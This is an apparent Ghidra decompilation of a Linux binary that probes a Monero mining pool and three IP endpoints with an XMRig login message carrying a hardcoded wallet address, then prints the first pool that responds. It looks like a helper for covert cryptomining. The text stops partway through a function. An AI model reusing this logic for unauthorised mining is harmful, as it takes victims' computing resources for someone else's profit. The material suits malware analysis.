/*
 * Decompiled by Ghidra 11.4.3
 * Program: 5c96cf20bbbd5084_chooseServer1
 * Arch: x86:LE:64:default
 */

// ---------------------------------------------------------
// Function: FUN_00400120 @ 00400120
// ---------------------------------------------------------

undefined8 FUN_00400120(void)

{
  undefined8 in_RAX;
  
  FUN_0040025a();
  FUN_00409550();
  return in_RAX;
}


// ---------------------------------------------------------
// Function: FUN_00400130 @ 00400130
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x004001a2) */
/* WARNING: Removing unreachable block (ram,0x004001ac) */

void FUN_00400130(undefined4 param_1)

{
  undefined8 uStack_18;
  undefined1 auStack_10 [4];
  undefined4 local_c;
  
  local_c = param_1;
  FUN_00400bad();
  FUN_00400bae();
  FUN_00409317();
  FUN_00405e4b(local_c);
  FUN_00400b62(FUN_004008ff,uStack_18,auStack_10,FUN_00400120,FUN_00409573,0);
  return;
}


// ---------------------------------------------------------
// Function: entry @ 00400154
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x004001a2) */
/* WARNING: Removing unreachable block (ram,0x004001ac) */

void processEntry entry(undefined8 param_1,undefined8 param_2)

{
  FUN_00400b62(FUN_004008ff,param_2,&stack0x00000008,FUN_00400120,FUN_00409573,0);
  return;
}


// ---------------------------------------------------------
// Function: FUN_0040018d @ 0040018d
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x004001a2) */
/* WARNING: Removing unreachable block (ram,0x004001ac) */

void FUN_0040018d(void)

{
  return;
}


// ---------------------------------------------------------
// Function: FUN_004001b6 @ 004001b6
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x004001e9) */

void FUN_004001b6(void)

{
  return;
}


// ---------------------------------------------------------
// Function: FUN_004001f3 @ 004001f3
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x00400228) */
/* WARNING: Removing unreachable block (ram,0x00400247) */

void FUN_004001f3(void)

{
  if (DAT_0060b220 == '\0') {
    FUN_0040018d();
    DAT_0060b220 = '\x01';
  }
  return;
}


// ---------------------------------------------------------
// Function: FUN_0040025a @ 0040025a
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x00400268) */
/* WARNING: Removing unreachable block (ram,0x0040028c) */

void FUN_0040025a(void)

{
  FUN_004001b6();
  return;
}


// ---------------------------------------------------------
// Function: FUN_00400294 @ 00400294
// ---------------------------------------------------------

undefined8 FUN_00400294(undefined8 param_1,ulong param_2)

{
  undefined8 uVar1;
  ulong uVar2;
  long lVar3;
  long lVar4;
  char *apcStack_40 [5];
  uint uStack_14;
  code *pcStack_10;
  
  lVar4 = 0x16;
  pcStack_10 = FUN_004002a2;
  FUN_00400130();
  if (param_2 < 10) {
    uVar1 = 0;
  }
  else {
    pcStack_10 = (code *)&stack0xfffffffffffffff8;
    uVar2 = FUN_00405330(lVar4);
    if (uVar2 == param_2) {
      if (*(char *)(lVar4 + (param_2 - 1)) == '\n') {
        apcStack_40[0] = "\"jsonrpc\":";
        apcStack_40[1] = "\"id\":1";
        apcStack_40[2] = "\"status\":\"OK\"";
        apcStack_40[3] = "\"algo\":\"rx/0\"";
        for (uStack_14 = 0; uStack_14 < 4; uStack_14 = uStack_14 + 1) {
          lVar3 = FUN_00405810(lVar4,apcStack_40[(int)uStack_14]);
          if (lVar3 == 0) {
            return 0;
          }
        }
        uVar1 = 1;
      }
      else {
        uVar1 = 0;
      }
    }
    else {
      uVar1 = 0;
    }
  }
  return uVar1;
}


// ---------------------------------------------------------
// Function: FUN_004002a2 @ 004002a2
// ---------------------------------------------------------

undefined8 FUN_004002a2(long param_1,ulong param_2)

{
  undefined8 uVar1;
  ulong uVar2;
  long lVar3;
  char *local_38 [5];
  uint local_c;
  
  if (param_2 < 10) {
    uVar1 = 0;
  }
  else {
    uVar2 = FUN_00405330(param_1);
    if (uVar2 == param_2) {
      if (*(char *)(param_1 + (param_2 - 1)) == '\n') {
        local_38[0] = "\"jsonrpc\":";
        local_38[1] = "\"id\":1";
        local_38[2] = "\"status\":\"OK\"";
        local_38[3] = "\"algo\":\"rx/0\"";
        for (local_c = 0; local_c < 4; local_c = local_c + 1) {
          lVar3 = FUN_00405810(param_1,local_38[(int)local_c]);
          if (lVar3 == 0) {
            return 0;
          }
        }
        uVar1 = 1;
      }
      else {
        uVar1 = 0;
      }
    }
    else {
      uVar1 = 0;
    }
  }
  return uVar1;
}


// ---------------------------------------------------------
// Function: FUN_0040035a @ 0040035a
// ---------------------------------------------------------

undefined8 FUN_0040035a(undefined8 param_1,undefined8 param_2)

{
  ulong *puVar1;
  char cVar2;
  int iVar3;
  int *piVar4;
  long lVar5;
  ulong local_958 [16];
  undefined1 local_8d8 [2056];
  undefined4 local_d0;
  int local_cc;
  undefined8 local_c8;
  undefined8 local_c0;
  long local_b0;
  undefined1 local_a8 [4];
  undefined4 local_a4;
  undefined4 local_a0;
  undefined4 local_9c;
  ulong local_78;
  long local_70;
  ulong local_68;
  int local_5c;
  long local_58;
  ulong local_50;
  char *local_48;
  int local_3c;
  long local_38;
  ulong local_30;
  ulong local_28;
  ulong *local_20;
  int local_14;
  long local_10;
  
  FUN_00405985(local_a8,0,0x30);
  local_a4 = 0;
  local_a0 = 1;
  local_9c = 6;
  FUN_00405b5b(10);
  local_3c = FUN_00400d5b(param_1,param_2,local_a8,&local_b0);
  FUN_00405b5b(0);
  if (local_3c == 0) {
    local_48 = 
    "{\"id\":1,\"jsonrpc\":\"2.0\",\"method\":\"login\",\"params\":{\"login\":\"48edfHu7V9Z84YzzMa6fUueoELZ9ZRXq9VetWzYGzKt52XU5xvqgzYnDK9URnRoJMk1j8nLwEVsaSWJ4fhdUyZijBGUicoD\",\"pass\":\"x\",\"agent\":\"XMRig/5.4.0 (Linux x86_64) libuv/1.43.0 gcc/11.2.0\",\"algo\":[\"rx/0\"]}}\n"
    ;
    local_50 = FUN_00405330(
                           "{\"id\":1,\"jsonrpc\":\"2.0\",\"method\":\"login\",\"params\":{\"login\":\"48edfHu7V9Z84YzzMa6fUueoELZ9ZRXq9VetWzYGzKt52XU5xvqgzYnDK9URnRoJMk1j8nLwEVsaSWJ4fhdUyZijBGUicoD\",\"pass\":\"x\",\"agent\":\"XMRig/5.4.0 (Linux x86_64) libuv/1.43.0 gcc/11.2.0\",\"algo\":[\"rx/0\"]}}\n"
                           );
    for (local_10 = local_b0; local_10 != 0; local_10 = *(long *)(local_10 + 0x28)) {
      if ((*(int *)(local_10 + 4) == 2) || (*(int *)(local_10 + 4) == 10)) {
        if (*(int *)(local_10 + 4) == 2) {
          local_58 = *(long *)(local_10 + 0x18) + 4;
        }
        else {
          local_58 = *(long *)(local_10 + 0x18) + 8;
        }
        local_5c = FUN_004029ec(*(undefined4 *)(local_10 + 4),*(undefined4 *)(local_10 + 8),
                                *(undefined4 *)(local_10 + 0xc));
        if (local_5c != -1) {
          iVar3 = FUN_00400bcf(local_5c,3,0);
          local_68 = (ulong)iVar3;
          if (-1 < (long)local_68) {
            FUN_00400bcf(local_5c,4,local_68 | 0x800);
          }
          iVar3 = FUN_00400d28(local_5c,*(undefined8 *)(local_10 + 0x18),
                               *(undefined4 *)(local_10 + 0x10));
          if (iVar3 != 0) {
            piVar4 = (int *)FUN_00400b9f();
            if (*piVar4 != 0x73) {
              FUN_00405b9b(local_5c);
              goto LAB_0040083b;
            }
            local_c8 = 10;
            local_c0 = 0;
            local_20 = local_958;
            for (local_14 = 0x10; puVar1 = local_20, local_14 != 0; local_14 = local_14 + -1) {
              local_20 = local_20 + 1;
              *puVar1 = 0;
            }
            local_958[(ulong)(long)local_5c >> 6] =
                 local_958[(ulong)(long)local_5c >> 6] | 1L << ((byte)local_5c & 0x3f);
            local_3c = FUN_00402ba1(local_5c + 1,0,local_958,0,&local_c8);
            if (local_3c < 0) {
              FUN_00400294();
            }
            else if (local_3c == 0) {
              FUN_00405b9b(local_5c);
              goto LAB_0040083b;
            }
            if ((local_958[(ulong)(long)local_5c >> 6] >> ((byte)local_5c & 0x3f) & 1) == 0) {
              FUN_00400294();
            }
            else {
              local_cc = -1;
              local_d0 = 4;
              iVar3 = FUN_00400fd5(local_5c,1,4,&local_cc,&local_d0);
              if (iVar3 < 0) {
                FUN_00400294();
              }
              if (local_cc != 0) {
                FUN_00405b9b(local_5c);
                goto LAB_0040083b;
              }
            }
          }
          FUN_00400bcf(local_5c,4,local_68);
          local_c8 = 10;
          local_c0 = 0;
          FUN_004029c5(local_5c,1,0x15,&local_c8,0x10);
          local_c8 = 10;
          local_c0 = 0;
          FUN_004029c5(local_5c,1,0x14,&local_c8,0x10);
          local_28 = 0;
          while ((local_28 < local_50 &&
                 (local_70 = FUN_00402989(local_5c,local_48 + local_28,local_50 - local_28,0),
                 -1 < local_70))) {
            local_28 = local_28 + local_70;
          }
          if (local_28 == local_50) {
            FUN_00405985(local_8d8,0,0x800);
            local_78 = 0x7f8;
            local_30 = 0;
            do {
              if (((local_78 <= local_30) ||
                  (local_38 = FUN_00401e61(local_5c,local_8d8 + local_30,local_78 - local_30,0),
                  local_38 < 0)) || (local_38 == 0)) break;
              local_30 = local_30 + local_38;
              lVar5 = FUN_00405200(local_8d8,10);
            } while (lVar5 == 0);
            FUN_00405b9b(local_5c);
            if ((-1 < local_38) && (cVar2 = FUN_004002a2(local_8d8,local_30), cVar2 != '\0')) {
              thunk_FUN_004077b0(local_b0);
              return 1;
            }
          }
          else {
            FUN_00405b9b(local_5c);
          }
        }
      }
LAB_0040083b:
    }
    thunk_FUN_004077b0(local_b0);
  }
  return 0;
}


// ---------------------------------------------------------
// Function: FUN_00400868 @ 00400868
// ---------------------------------------------------------

undefined8 FUN_00400868(undefined8 param_1,undefined8 param_2)

{
  char cVar1;
  undefined8 uVar2;
  uint local_14 [2];
  int local_c;
  
  local_c = FUN_00402abe();
  if (local_c == -1) {
    FUN_00402f6d("fork failed:");
    FUN_00400130(2);
  }
  if (local_c == 0) {
    cVar1 = FUN_0040035a(param_1,param_2);
    if (cVar1 != '\0') {
      FUN_00400130(0);
    }
    FUN_00400130(2);
  }
  FUN_00402b39(local_14);
  if (((local_14[0] & 0x7f) == 0) && (((int)local_14[0] >> 8 & 0xffU) == 0)) {
    uVar2 = 1;
  }
  else {
    uVar2 = 0;
  }
  return uVar2;
}


// ---------------------------------------------------------
// Function: FUN_004008ff @ 004008ff
// ---------------------------------------------------------

undefined8 FUN_004008ff(void)

{
  char cVar1;
  char *local_58 [9];
  uint local_c;
  
  local_58[0] = "pool.supportxmr.com";
  local_58[1] = "80";
  local_58[2] = "141.94.96.195";
  local_58[3] = "80";
  local_58[4] = "141.94.96.71";
  local_58[5] = "80";
  local_58[6] = "141.94.96.144";
  local_58[7] = "80";
  local_c = 0;
  while( true ) {
    if (3 < local_c) {
      FUN_00403102("127.0.0.1:4444");
      return 0;
    }
    cVar1 = FUN_00400868(local_58[(long)(int)local_c * 2],local_58[(long)(int)local_c * 2 + 1]);
    if (cVar1 != '\0') break;
    local_c = local_c + 1;
  }
  FUN_00403064("%s:%s\n",local_58[(long)(int)local_c * 2],local_58[(long)(int)local_c * 2 + 1]);
  return 0;
}


// ---------------------------------------------------------
// Function: FUN_004009e9 @ 004009e9
// ---------------------------------------------------------

void FUN_004009e9(void)

{
  return;
}


// ---------------------------------------------------------
// Function: FUN_004009ea @ 004009ea
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x00400b25) */
/* WARNING: Globals starting with '_' overlap smaller symbols at the same address */

long FUN_004009ea(long param_1,char *param_2)

{
  long lVar1;
  char cVar2;
  ulong uVar3;
  char *pcVar4;
  ulong *puVar5;
  long lVar6;
  char *pcVar7;
  undefined4 *puVar9;
  byte bVar10;
  undefined4 local_150;
  byte abStack_14a [18];
  ulong local_138 [6];
  undefined8 local_108;
  long local_e0;
  long local_d8;
  long local_d0;
  long local_c8;
  undefined8 local_b8;
  long local_80;
  undefined8 local_70;
  undefined8 local_38;
  char *pcVar8;
  
  bVar10 = 0;
  puVar5 = local_138;
  for (lVar6 = 0x4c; lVar6 != 0; lVar6 = lVar6 + -1) {
    *(undefined4 *)puVar5 = 0;
    puVar5 = (ulong *)((long)puVar5 + 4);
  }
  lVar6 = 0;
  do {
    lVar1 = lVar6 * 8;
    lVar6 = lVar6 + 1;
  } while (*(long *)(param_1 + lVar1) != 0);
  DAT_0060bf50 = (ulong *)(param_1 + lVar6 * 8);
  for (puVar5 = DAT_0060bf50; uVar3 = *puVar5, uVar3 != 0; puVar5 = puVar5 + 2) {
    if (uVar3 < 0x26) {
      local_138[uVar3] = puVar5[1];
    }
  }
  _DAT_0060bf20 = local_b8;
  _DAT_0060bfb0 = local_38;
  _DAT_0060bf78 = local_108;
  pcVar8 = param_2;
  pcVar4 = param_2;
  if (param_2 != (char *)0x0) {
    while( true ) {
      _DAT_0060b270 = pcVar4;
      pcVar7 = pcVar8 + 1;
      cVar2 = *pcVar8;
      _DAT_0060b278 = param_2;
      if (cVar2 == '\0') break;
      pcVar8 = pcVar7;
      pcVar4 = _DAT_0060b270;
      if (cVar2 == '/') {
        pcVar4 = pcVar7;
      }
    }
  }
  _DAT_0060b6a8 = param_1;
  FUN_00405cc2(local_138);
  FUN_004009e9(local_70);
  if (((local_e0 != local_d8) || (local_d0 != local_c8)) || (local_80 != 0)) {
    puVar9 = &local_150;
    for (lVar6 = 6; lVar6 != 0; lVar6 = lVar6 + -1) {
      *puVar9 = 0;
      puVar9 = puVar9 + (ulong)bVar10 * -2 + 1;
    }
    abStack_14a[2] = 1;
    abStack_14a[3] = 0;
    abStack_14a[4] = 0;
    abStack_14a[5] = 0;
    abStack_14a[10] = 2;
    abStack_14a[0xb] = 0;
    abStack_14a[0xc] = 0;
    abStack_14a[0xd] = 0;
    local_c8 = 7;
    syscall();
    lVar6 = 0;
    do {
      if ((abStack_14a[lVar6 * 8] & 0x20) != 0) {
        local_c8 = 2;
        syscall();
      }
      lVar6 = lVar6 + 1;
    } while (lVar6 != 3);
    _DAT_0060bf48 = 1;
  }
  return local_c8;
}


// ---------------------------------------------------------
// Function: FUN_00400b42 @ 00400b42
// ---------------------------------------------------------

void FUN_00400b42(void)

{
  undefined8 *puVar1;
  
  FUN_00400120();
  for (puVar1 = &DAT_0060afd8; puVar1 < &DAT_0060afd8; puVar1 = puVar1 + 1) {
    (*(code *)*puVar1)();
  }
  return;
}


// ---------------------------------------------------------
// Function: FUN_00400b62 @ 00400b62
// ---------------------------------------------------------

long FUN_00400b62(code *param_1,int param_2,undefined8 *param_3)

{
  undefined4 uVar1;
  long *in_FS_OFFSET;
  
  FUN_004009ea(param_3 + (long)param_2 + 1,*param_3);
  FUN_00400b42();
  uVar1 = (*param_1)(param_2,param_3,param_3 + (long)param_2 + 1);
  FUN_00400130(uVar1);
  return *in_FS_OFFSET + 0x44;
}


// ---------------------------------------------------------
// Function: FUN_00400b9f @ 00400b9f
// ---------------------------------------------------------

long FUN_00400b9f(void)

{
  long *in_FS_OFFSET;
  
  return *in_FS_OFFSET + 0x44;
}


// ---------------------------------------------------------
// Function: FUN_00400bad @ 00400bad
// ---------------------------------------------------------

void FUN_00400bad(void)

{
  return;
}


// ---------------------------------------------------------
// Function: FUN_00400bae @ 00400bae
// ---------------------------------------------------------

void FUN_00400bae(void)

{
  undefined8 *puVar1;
  
  puVar1 = &DAT_0060afd8;
  while (&DAT_0060afd8 < puVar1) {
    puVar1 = puVar1 + -1;
    (*(code *)*puVar1)();
  }
  FUN_00409573();
  return;
}


// ---------------------------------------------------------
// Function: FUN_00400bcf @ 00400bcf
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x00400c4c) */
/* WARNING: Removing unreachable block (ram,0x00400c69) */
/* WARNING: Removing unreachable block (ram,0x00400c75) */
/* WARNING: Removing unreachable block (ram,0x00400c78) */
/* WARNING: Removing unreachable block (ram,0x00400c97) */
/* WARNING: Removing unreachable block (ram,0x00400ca7) */
/* WARNING: Removing unreachable block (ram,0x00400cab) */
/* WARNING: Removing unreachable block (ram,0x00400cb5) */
/* WARNING: Removing unreachable block (ram,0x00400cbe) */

undefined8 FUN_00400bcf(int param_1,int param_2,undefined1 *param_3)

{
  undefined8 uVar1;
  long lVar2;
  undefined1 local_58 [8];
  undefined4 local_50;
  undefined1 *local_48;
  undefined1 *local_40;
  undefined1 local_38 [16];
  undefined1 *local_28;
  
  local_48 = &stack0x00000008;
  local_50 = 0x10;
  local_40 = local_38;
  local_28 = param_3;
  if (param_2 == 7) {
    uVar1 = thunk_FUN_00405a49(0x48,(long)param_1,7,param_3,0,0,0);
    uVar1 = FUN_00400d00(uVar1);
  }
  else {
    if (param_2 == 9) {
      lVar2 = 0x10;
      syscall();
      param_3 = local_58;
    }
    else if (param_2 == 0x406) {
      syscall();
      lVar2 = 2;
      syscall();
      param_3 = (undefined1 *)0x1;
    }
    else {
      lVar2 = (long)param_2;
      syscall();
    }
    uVar1 = FUN_00400d00(0x48,lVar2,param_3);
  }
  return uVar1;
}


// ---------------------------------------------------------
// Function: FUN_00400d00 @ 00400d00
// ---------------------------------------------------------

ulong FUN_00400d00(ulong param_1)

{
  int *piVar1;
  
  if (param_1 < 0xfffffffffffff001) {
    return param_1;
  }
  piVar1 = (int *)FUN_00400b9f();
  *piVar1 = -(int)param_1;
  return 0xffffffffffffffff;
}


// ---------------------------------------------------------
// Function: FUN_00400d28 @ 00400d28
// ---------------------------------------------------------

void FUN_00400d28(int param_1,undefined8 param_2,undefined4 param_3)

{
  undefined8 uVar1;
  
  uVar1 = thunk_FUN_00405a49(0x2a,(long)param_1,param_2,param_3,0,0,0);
  FUN_00400d00(uVar1);
  return;
}


// ---------------------------------------------------------
// Function: thunk_FUN_004077b0 @ 00400d56
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x00407af2) */
/* WARNING: Removing unreachable block (ram,0x004078e0) */
/* WARNING: Removing unreachable block (ram,0x00407b71) */
/* WARNING: Removing unreachable block (ram,0x00407924) */

void thunk_FUN_004077b0(long param_1)

{
  int *piVar1;
  long lVar2;
  bool bVar3;
  int iVar4;
  ulong uVar5;
  ulong uVar6;
  long lVar7;
  ulong *puVar8;
  ulong *puVar9;
  ulong uVar10;
  long lVar11;
  long lStack_48;
  uint uStack_3c;
  
  if (param_1 == 0) {
    return;
  }
  puVar8 = (ulong *)(param_1 + -0x10);
  uVar10 = *(ulong *)(param_1 + -8);
  if ((uVar10 & 1) == 0) {
    uVar5 = *(ulong *)(param_1 + -0x10);
    if ((uVar5 & 1) == 0) {
      FUN_00407e92((long)puVar8 - uVar5,(uVar10 & 0xfffffffffffffffe) + uVar5);
      return;
    }
    do {
                    /* WARNING: Do nothing block with infinite loop */
    } while( true );
  }
  uVar5 = uVar10 & 0xfffffffffffffffe;
  puVar9 = (ulong *)((long)puVar8 + uVar5);
  if (uVar10 != *puVar9) {
    do {
                    /* WARNING: Do nothing block with infinite loop */
    } while( true );
  }
  bVar3 = false;
  uVar10 = uVar5;
LAB_00407808:
  uVar6 = *puVar8 & puVar9[1];
  do {
    if ((uVar6 & 1) != 0) {
      puVar8[1] = uVar10 | 1;
      *puVar9 = uVar10 | 1;
      uVar6 = (uVar10 >> 5) - 1;
      if (uVar6 < 0x21) {
        uStack_3c = (uint)uVar6;
        lVar11 = (long)(int)uStack_3c;
        lStack_48 = uVar6 * 0x18;
        lVar7 = lStack_48 + 8;
      }
      else if (uVar6 < 0x200) {
        uStack_3c = (uint)(byte)(&DAT_0040a5fc)[uVar6 >> 3];
        lVar11 = (long)(int)uStack_3c;
        lStack_48 = (ulong)(byte)(&DAT_0040a5fc)[uVar6 >> 3] * 0x18;
        lVar7 = lStack_48 + 8;
      }
      else if (uVar6 < 0x1c01) {
        uStack_3c = (byte)(&DAT_0040a5fc)[uVar6 >> 7] + 0x10;
        lVar11 = (long)(int)uStack_3c;
        lStack_48 = lVar11 * 0x18;
        lVar7 = lStack_48 + 8;
      }
      else {
        lVar7 = 0x5f0;
        lStack_48 = 0x5e8;
        uStack_3c = 0x3f;
        lVar11 = 0x3f;
      }
      piVar1 = (int *)((long)&DAT_0060b8c0 + lVar7);
      if (DAT_0060bf4c != 0) {
        LOCK();
        iVar4 = *(int *)((long)&DAT_0060b8c0 + lVar7);
        *(int *)((long)&DAT_0060b8c0 + lVar7) = 1;
        UNLOCK();
        if (iVar4 != 0) {
          do {
            FUN_0040896b(piVar1,lVar7 + 0x60b8c4,1,1);
            LOCK();
            iVar4 = *piVar1;
            *piVar1 = 1;
            UNLOCK();
          } while (iVar4 != 0);
        }
      }
      lVar2 = lVar11 * 0x18;
      if (*(long *)(&DAT_0060b8d0 + lVar2) == 0) {
        *(long *)(&DAT_0060b8d8 + lVar2) = (long)&DAT_0060b8c0 + lStack_48;
        *(long *)(&DAT_0060b8d0 + lVar2) = (long)&DAT_0060b8c0 + lStack_48;
      }
      iVar4 = DAT_0060bec8;
      if (DAT_0060bf4c == 0) {
LAB_0040788f:
        uVar6 = *puVar8 & puVar9[1];
        iVar4 = DAT_0060bec8;
      }
      else {
        LOCK();
        DAT_0060bec8 = 1;
        UNLOCK();
        if (iVar4 == 0) goto LAB_0040788f;
        do {
          DAT_0060bec8 = 1;
          FUN_0040896b(&DAT_0060bec8,&DAT_0060becc,1,1);
          iVar4 = DAT_0060bec8;
          LOCK();
          DAT_0060bec8 = 1;
          UNLOCK();
        } while (iVar4 != 0);
        uVar6 = *puVar8 & puVar9[1];
        iVar4 = DAT_0060bec8;
      }
      DAT_0060bec8 = iVar4;
      if ((uVar6 & 1) != 0) {
        if ((DAT_0060b8c0 >> ((ulong)uStack_3c & 0x3f) & 1) == 0) {
          LOCK();
          DAT_0060b8c0 = DAT_0060b8c0 | 1L << ((byte)uStack_3c & 0x3f);
          UNLOCK();
        }
        puVar8[1] = uVar10;
        *puVar9 = uVar10;
        if (iVar4 != 0) {
          DAT_0060bec8 = 0;
          LOCK();
          UNLOCK();
          if (DAT_0060becc != 0) {
            syscall();
          }
        }
        puVar8[2] = (long)&DAT_0060b8c0 + lStack_48;
        puVar8[3] = *(ulong *)(&DAT_0060b8d8 + lVar11 * 0x18);
        *(ulong **)(&DAT_0060b8d8 + lStack_48) = puVar8;
        *(ulong **)(puVar8[3] + 0x10) = puVar8;
        if (bVar3) {
          uVar10 = (long)puVar8 + 0x101fU & 0xfffffffffffff000;
          FUN_00407d51(uVar10,((ulong)(puVar9 + -4) & 0xfffffffffffff000) - uVar10,4);
        }
        if (*piVar1 == 0) {
          return;
        }
        *piVar1 = 0;
        LOCK();
        UNLOCK();
        if (*(int *)((long)&DAT_0060b8c0 + lVar7 + 4) == 0) {
          return;
        }
        syscall();
        return;
      }
      if (iVar4 != 0) {
        DAT_0060bec8 = 0;
        LOCK();
        UNLOCK();
        if (DAT_0060becc != 0) {
          syscall();
        }
      }
      if (*piVar1 != 0) {
        *piVar1 = 0;
        LOCK();
        UNLOCK();
        if (*(int *)((long)&DAT_0060b8c0 + lVar7 + 4) != 0) {
          syscall();
        }
      }
    }
    iVar4 = FUN_00406c50(puVar8);
    if (iVar4 != 0) {
      puVar8 = (ulong *)((long)puVar8 - (*puVar8 & 0xfffffffffffffffe));
      uVar6 = puVar8[1] & 0xfffffffffffffffe;
      uVar10 = uVar10 + uVar6;
      if ((0x28000 < uVar5 + uVar6) && (uVar6 < (uVar5 + uVar6 ^ uVar6))) {
        bVar3 = true;
      }
    }
    iVar4 = FUN_00406990(puVar9);
    if (iVar4 == 0) goto LAB_00407808;
    uVar6 = puVar9[1] & 0xfffffffffffffffe;
    uVar10 = uVar10 + uVar6;
    if ((0x28000 < uVar5 + uVar6) && (uVar6 < (uVar5 + uVar6 ^ uVar6))) {
      bVar3 = true;
    }
    puVar9 = (ulong *)((long)puVar9 + uVar6);
    uVar6 = *puVar8 & puVar9[1];
  } while( true );
}


// ---------------------------------------------------------
// Function: FUN_00400d5b @ 00400d5b
// ---------------------------------------------------------

int FUN_00400d5b(long param_1,long param_2,uint *param_3,undefined8 *param_4)

{
  byte bVar1;
  byte bVar2;
  undefined2 uVar3;
  int iVar4;
  int iVar5;
  int iVar6;
  undefined4 *puVar7;
  long lVar8;
  uint uVar9;
  undefined8 uVar10;
  undefined1 *puVar11;
  uint uVar12;
  long lVar13;
  undefined4 *puVar14;
  uint uVar15;
  undefined4 uVar16;
  uint uVar17;
  long lVar18;
  undefined4 *puVar19;
  byte bVar20;
  undefined4 *local_6b8;
  int local_6ac;
  undefined4 *local_6a8;
  byte local_680 [8];
  undefined1 local_678 [256];
  undefined1 local_578 [8];
  undefined1 local_570 [1344];
  
  bVar20 = 0;
  if ((param_1 != 0) || (iVar5 = -2, param_2 != 0)) {
    if (param_3 == (uint *)0x0) {
      uVar15 = 0;
      uVar9 = 0;
      uVar17 = 0;
      uVar12 = 0;
    }
    else {
      uVar17 = *param_3;
      uVar12 = param_3[1];
      uVar9 = param_3[3];
      uVar15 = param_3[2];
      if ((uVar17 & 0xfffffbc0) != 0) {
        return -1;
      }
      if (10 < uVar12) {
        return -6;
      }
      if ((1L << ((byte)uVar12 & 0x3f) & 0x405U) == 0) {
        return -6;
      }
    }
    iVar4 = FUN_00401b8b(local_680,param_2,uVar9,uVar15,uVar17);
    iVar5 = iVar4;
    if ((-1 < iVar4) &&
       (iVar5 = FUN_0040158e(local_578,local_678,param_1,uVar12,uVar17), -1 < iVar5)) {
      iVar6 = FUN_00405330(local_678);
      lVar13 = (long)(iVar5 * iVar4);
      puVar7 = (undefined4 *)FUN_00406810(1,lVar13 * 0x50 + 1 + (long)iVar6);
      if (puVar7 == (undefined4 *)0x0) {
        iVar5 = -10;
      }
      else {
        local_6b8 = (undefined4 *)0x0;
        if (iVar6 != 0) {
          local_6b8 = puVar7 + lVar13 * 0x14;
          FUN_00405953(local_6b8,local_678,(long)(iVar6 + 1));
        }
        puVar11 = local_570;
        local_6a8 = puVar7;
        for (local_6ac = 0; local_6ac != iVar5; local_6ac = local_6ac + 1) {
          puVar19 = local_6a8;
          for (lVar18 = 0; (int)lVar18 < iVar4; lVar18 = lVar18 + 1) {
            iVar6 = *(int *)(puVar11 + -8);
            lVar8 = 0xc;
            bVar1 = local_680[lVar18 * 4 + 3];
            bVar2 = local_680[lVar18 * 4 + 2];
            uVar16 = 0x10;
            if (iVar6 != 2) {
              uVar16 = 0x1c;
            }
            puVar14 = puVar19;
            for (; lVar8 != 0; lVar8 = lVar8 + -1) {
              *puVar14 = 0;
              puVar14 = puVar14 + (ulong)bVar20 * -2 + 1;
            }
            puVar19[1] = iVar6;
            puVar19[2] = (uint)bVar1;
            puVar19[3] = (uint)bVar2;
            puVar19[4] = uVar16;
            *(undefined4 **)(puVar19 + 6) = puVar19 + 0xc;
            *(undefined4 **)(puVar19 + 8) = local_6b8;
            *(undefined4 **)(puVar19 + 10) = puVar19 + 0x14;
            if (iVar6 == 2) {
              *(undefined2 *)(puVar19 + 0xc) = 2;
              uVar3 = FUN_00400ff9(*(undefined2 *)(local_680 + lVar18 * 4));
              puVar14 = puVar19 + 0xd;
              *(undefined2 *)((long)puVar19 + 0x32) = uVar3;
              uVar10 = 4;
LAB_00400f71:
              FUN_00405953(puVar14,puVar11,uVar10);
            }
            else if (iVar6 == 10) {
              *(undefined2 *)(puVar19 + 0xc) = 10;
              uVar3 = FUN_00400ff9(*(undefined2 *)(local_680 + lVar18 * 4));
              *(undefined2 *)((long)puVar19 + 0x32) = uVar3;
              puVar14 = puVar19 + 0xe;
              uVar10 = 0x10;
              puVar19[0x12] = *(undefined4 *)(puVar11 + -4);
              goto LAB_00400f71;
            }
            puVar19 = puVar19 + 0x14;
          }
          puVar11 = puVar11 + 0x1c;
          local_6a8 = local_6a8 + (long)iVar4 * 0x14;
        }
        *(undefined8 *)(puVar7 + lVar13 * 0x14 + -10) = 0;
        iVar5 = 0;
        *param_4 = puVar7;
      }
    }
  }
  return iVar5;
}


// ---------------------------------------------------------
// Function: FUN_00400fd5 @ 00400fd5
// ---------------------------------------------------------

void FUN_00400fd5(undefined8 param_1,int param_2,int param_3,undefined8 param_4,undefined8 param_5)

{
  syscall();
  FUN_00400d00(0x37,(long)param_2,(long)param_3,param_4,param_5,0);
  return;
}


// ---------------------------------------------------------
// Function: FUN_00400ff9 @ 00400ff9
// ---------------------------------------------------------

undefined2 FUN_00400ff9(undefined4 param_1)

{
  return CONCAT11((char)param_1,(char)((uint)param_1 >> 8));
}


// ---------------------------------------------------------
// Function: FUN_00400ffe @ 00400ffe
// ---------------------------------------------------------

bool FUN_00400ffe(char *param_1)

{
  int iVar1;
  long lVar2;
  
  lVar2 = FUN_00405430(param_1,0xff);
  if ((lVar2 - 1U < 0xfe) && (lVar2 = FUN_00407ec1(0,param_1,0), lVar2 != -1)) {
    while (((byte)(*param_1 - 0x2dU) < 2 ||
           ((*param_1 < '\0' || (iVar1 = FUN_00405bd9(), iVar1 != 0))))) {
      param_1 = param_1 + 1;
    }
    return *param_1 == '\0';
  }
  return false;
}


// ---------------------------------------------------------
// Function: FUN_00401053 @ 00401053
// ---------------------------------------------------------

uint FUN_00401053(long param_1,undefined8 param_2,undefined8 param_3,undefined4 param_4)

{
  char cVar1;
  int iVar2;
  long lVar3;
  long lVar4;
  uint *puVar5;
  undefined1 *puVar6;
  char *pcVar7;
  long lVar8;
  char *pcVar9;
  uint uVar10;
  uint uVar11;
  undefined1 local_728 [232];
  char local_640 [512];
  undefined1 local_440 [1040];
  
  lVar3 = FUN_00405330(param_3);
  lVar4 = FUN_00402c1b("/etc/hosts",local_728,local_440,0x408);
  if (lVar4 == 0) {
    puVar5 = (uint *)FUN_00400b9f();
    uVar10 = 0xfffffff5;
    if (*puVar5 < 0x15) {
